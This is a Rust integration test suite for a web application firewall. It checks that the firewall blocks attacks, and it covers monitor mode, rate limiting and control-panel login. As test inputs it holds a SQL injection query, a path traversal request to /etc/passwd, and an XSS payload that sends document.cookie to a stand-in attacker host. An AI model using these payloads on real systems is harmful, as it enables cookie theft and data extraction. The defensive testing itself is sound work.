use std::net::SocketAddr;

use axum::routing::{get, post};
use axum::{Json, Router};
use base64::engine::general_purpose::STANDARD as BASE64_STANDARD;
use base64::Engine;
use neurawaf_core::config::{AuthConfig, RateLimitConfig, WafConfig, WafMode};
use neurawaf_proxy::{build_router, AppState};
use serde_json::{json, Value};
use tokio::net::TcpListener;

async fn spawn_mock_upstream() -> SocketAddr {
    let app = Router::new()
        .route(
            "/api/hello",
            get(|| async { Json(json!({ "message": "hello from upstream" })) }),
        )
        .route(
            "/api/echo",
            post(|body: String| async move { Json(json!({ "received": body })) }),
        )
        .fallback(|| async { Json(json!({ "ok": true })) });

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        axum::serve(listener, app).await.unwrap();
    });
    addr
}

async fn spawn_waf(mut config: WafConfig) -> SocketAddr {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    config.server.listen_addr = addr.to_string();

    let state = AppState::from_config(config).unwrap();
    let router = build_router(state);

    tokio::spawn(async move {
        axum::serve(
            listener,
            router.into_make_service_with_connect_info::<SocketAddr>(),
        )
        .await
        .unwrap();
    });
    addr
}

fn config_with_auth_disabled(upstream: SocketAddr) -> WafConfig {
    let mut cfg = WafConfig::default();
    cfg.server.upstream_url = format!("http://{upstream}");
    cfg.auth.enabled = false;
    cfg
}

#[tokio::test]
async fn forwards_benign_requests_and_blocks_attacks() {
    let upstream = spawn_mock_upstream().await;
    let waf_addr = spawn_waf(config_with_auth_disabled(upstream)).await;

    let client = reqwest::Client::new();

    // 1. Health endpoint
    let health: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/health"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(health["status"], "ok");
    assert_eq!(health["service"], "neurawaf");

    // 2. Benign GET forwarded cleanly
    let ok_resp = client
        .get(format!("http://{waf_addr}/api/hello?lang=en"))
        .send()
        .await
        .unwrap();
    assert_eq!(ok_resp.status(), reqwest::StatusCode::OK);
    assert!(ok_resp.headers().contains_key("x-neurawaf-request-id"));
    assert_eq!(
        ok_resp.headers().get("x-neurawaf-decision").unwrap(),
        "allow"
    );
    let body: Value = ok_resp.json().await.unwrap();
    assert_eq!(body["message"], "hello from upstream");

    // 3. SQL injection query blocked with 403
    let sqli_resp = client
        .get(format!(
            "http://{waf_addr}/api/hello?id=1%27%20UNION%20SELECT%20username%20FROM%20information_schema.tables--"
        ))
        .send()
        .await
        .unwrap();
    assert_eq!(sqli_resp.status(), reqwest::StatusCode::FORBIDDEN);
    let sqli_json: Value = sqli_resp.json().await.unwrap();
    assert_eq!(sqli_json["error"], "blocked_by_neurawaf");

    // 4. XSS payload in POST body blocked with 403
    let xss_resp = client
        .post(format!("http://{waf_addr}/api/echo"))
        .body("<script>fetch('https://evil.test/?c='+document.cookie)</script>")
        .send()
        .await
        .unwrap();
    assert_eq!(xss_resp.status(), reqwest::StatusCode::FORBIDDEN);

    // 5. Path traversal blocked with 403
    let pt_resp = client
        .get(format!("http://{waf_addr}/files/../../etc/passwd"))
        .send()
        .await
        .unwrap();
    assert_eq!(pt_resp.status(), reqwest::StatusCode::FORBIDDEN);

    // 6. Metrics & live events reflect exact counts
    let metrics: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/metrics"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(metrics["total_requests"], 4);
    assert_eq!(metrics["allowed_requests"], 1);
    assert_eq!(metrics["blocked_requests"], 3);

    let blocked_events: Value = client
        .get(format!(
            "http://{waf_addr}/__neurawaf/api/events?decision=block"
        ))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(blocked_events.as_array().unwrap().len(), 3);
}

#[tokio::test]
async fn monitor_mode_flags_without_blocking() {
    let upstream = spawn_mock_upstream().await;
    let mut cfg = config_with_auth_disabled(upstream);
    cfg.policy.mode = WafMode::Monitor;
    let waf_addr = spawn_waf(cfg).await;

    let client = reqwest::Client::new();
    let resp = client
        .get(format!(
            "http://{waf_addr}/api/hello?q=%3Cscript%3Ealert(1)%3C/script%3E"
        ))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), reqwest::StatusCode::OK);
    assert_eq!(
        resp.headers().get("x-neurawaf-decision").unwrap(),
        "monitor_flag"
    );

    let metrics: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/metrics"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(metrics["monitored_flags"], 1);
    assert_eq!(metrics["blocked_requests"], 0);
}

#[tokio::test]
async fn enforces_rate_limiting() {
    let upstream = spawn_mock_upstream().await;
    let mut cfg = config_with_auth_disabled(upstream);
    cfg.rate_limit = RateLimitConfig {
        enabled: true,
        requests_per_window: 2,
        window_secs: 60,
    };
    let waf_addr = spawn_waf(cfg).await;

    let client = reqwest::Client::new();
    for _ in 0..2 {
        let resp = client
            .get(format!("http://{waf_addr}/api/hello"))
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), reqwest::StatusCode::OK);
    }

    let limited = client
        .get(format!("http://{waf_addr}/api/hello"))
        .send()
        .await
        .unwrap();
    assert_eq!(limited.status(), reqwest::StatusCode::TOO_MANY_REQUESTS);
    assert!(limited.headers().contains_key("retry-after"));
}

#[tokio::test]
async fn control_panel_auth_and_management_apis() {
    let upstream = spawn_mock_upstream().await;
    let mut cfg = WafConfig::default();
    cfg.server.upstream_url = format!("http://{upstream}");
    cfg.auth = AuthConfig {
        enabled: true,
        username: "admin".to_string(),
        password: Some("super-secret-password".to_string()),
        api_token: Some("neurawaf_ci_token_42".to_string()),
        ..AuthConfig::default()
    };
    let waf_addr = spawn_waf(cfg).await;

    let client = reqwest::Client::new();

    // 1. Static panel assets and health probe remain accessible without auth
    let html_resp = client
        .get(format!("http://{waf_addr}/__neurawaf/"))
        .send()
        .await
        .unwrap();
    assert_eq!(html_resp.status(), reqwest::StatusCode::OK);
    assert!(html_resp.text().await.unwrap().contains("NeuraWAF"));

    let health: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/health"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(health["status"], "ok");
    assert_eq!(health["auth_enabled"], true);

    let auth_status: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/api/auth/status"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(auth_status["enabled"], true);
    assert_eq!(auth_status["authenticated"], false);

    // 2. Protected Control Plane APIs reject unauthenticated callers with 401
    for path in [
        "/__neurawaf/metrics",
        "/__neurawaf/api/overview",
        "/__neurawaf/api/events",
        "/__neurawaf/api/policy",
        "/__neurawaf/api/ip-lists",
    ] {
        let resp = client
            .get(format!("http://{waf_addr}{path}"))
            .send()
            .await
            .unwrap();
        assert_eq!(
            resp.status(),
            reqwest::StatusCode::UNAUTHORIZED,
            "expected 401 on {path}"
        );
        assert!(resp.headers().contains_key("www-authenticate"));
    }

    // 3. Invalid login returns 401
    let bad_login = client
        .post(format!("http://{waf_addr}/__neurawaf/api/auth/login"))
        .json(&json!({ "username": "admin", "password": "wrong-password" }))
        .send()
        .await
        .unwrap();
    assert_eq!(bad_login.status(), reqwest::StatusCode::UNAUTHORIZED);

    // 4. Valid login issues HttpOnly; SameSite=Strict session cookie
    let login_resp = client
        .post(format!("http://{waf_addr}/__neurawaf/api/auth/login"))
        .json(&json!({ "username": "admin", "password": "super-secret-password" }))
        .send()
        .await
        .unwrap();
    assert_eq!(login_resp.status(), reqwest::StatusCode::OK);
    let set_cookie = login_resp
        .headers()
        .get("set-cookie")
        .unwrap()
        .to_str()
        .unwrap()
        .to_string();
    assert!(set_cookie.contains("HttpOnly"));
    assert!(set_cookie.contains("SameSite=Strict"));
    let cookie_pair = set_cookie.split(';').next().unwrap().to_string();

    // 5. Authenticated overview, playground, live policy update, and IP blocklist work with session cookie
    let overview: Value = client
        .get(format!("http://{waf_addr}/__neurawaf/api/overview"))
        .header("cookie", &cookie_pair)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(overview["health"]["status"], "ok");

    let verdict: Value = client
        .post(format!("http://{waf_addr}/__neurawaf/api/inspect"))
        .header("cookie", &cookie_pair)
        .json(&json!({
            "method": "GET",
            "path": "/search",
            "query": "q=' UNION SELECT password FROM information_schema.tables -- "
        }))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(verdict["decision"], "block");

    let update_resp = client
        .put(format!("http://{waf_addr}/__neurawaf/api/policy"))
        .header("cookie", &cookie_pair)
        .json(&json!({
            "mode": "monitor",
            "block_threshold": 0.65,
            "rule_weight": 0.65,
            "ai_weight": 0.35
        }))
        .send()
        .await
        .unwrap();
    assert_eq!(update_resp.status(), reqwest::StatusCode::OK);

    let probe_after_monitor = client
        .get(format!(
            "http://{waf_addr}/api/hello?q=%3Cscript%3Ealert(1)%3C/script%3E"
        ))
        .send()
        .await
        .unwrap();
    assert_eq!(probe_after_monitor.status(), reqwest::StatusCode::OK);
    assert_eq!(
        probe_after_monitor
            .headers()
            .get("x-neurawaf-decision")
            .unwrap(),
        "monitor_flag"
    );

    // Runtime IP blocklist via static Bearer API token
    let block_ip_resp = client
        .post(format!("http://{waf_addr}/__neurawaf/api/ip-lists"))
        .bearer_auth("neurawaf_ci_token_42")
        .json(&json!({ "ip": "203.0.113.9", "list": "blocklist" }))
        .send()
        .await
        .unwrap();
    assert_eq!(block_ip_resp.status(), reqwest::StatusCode::OK);

    let denied = client
        .get(format!("http://{waf_addr}/api/hello"))
        .header("x-forwarded-for", "203.0.113.9")
        .send()
        .await
        .unwrap();
    assert_eq!(denied.status(), reqwest::StatusCode::FORBIDDEN);

    // Unblock via HTTP Basic auth
    let basic_val = format!(
        "Basic {}",
        BASE64_STANDARD.encode("admin:super-secret-password")
    );
    let unblock_resp = client
        .delete(format!("http://{waf_addr}/__neurawaf/api/ip-lists"))
        .header("authorization", &basic_val)
        .json(&json!({ "ip": "203.0.113.9", "list": "blocklist" }))
        .send()
        .await
        .unwrap();
    assert_eq!(unblock_resp.status(), reqwest::StatusCode::OK);

    let allowed_again = client
        .get(format!("http://{waf_addr}/api/hello"))
        .header("x-forwarded-for", "203.0.113.9")
        .send()
        .await
        .unwrap();
    assert_eq!(allowed_again.status(), reqwest::StatusCode::OK);

    // 6. Logout revokes the session cookie immediately
    let logout_resp = client
        .post(format!("http://{waf_addr}/__neurawaf/api/auth/logout"))
        .header("cookie", &cookie_pair)
        .send()
        .await
        .unwrap();
    assert_eq!(logout_resp.status(), reqwest::StatusCode::OK);

    let after_logout = client
        .get(format!("http://{waf_addr}/__neurawaf/api/overview"))
        .header("cookie", &cookie_pair)
        .send()
        .await
        .unwrap();
    assert_eq!(after_logout.status(), reqwest::StatusCode::UNAUTHORIZED);
}
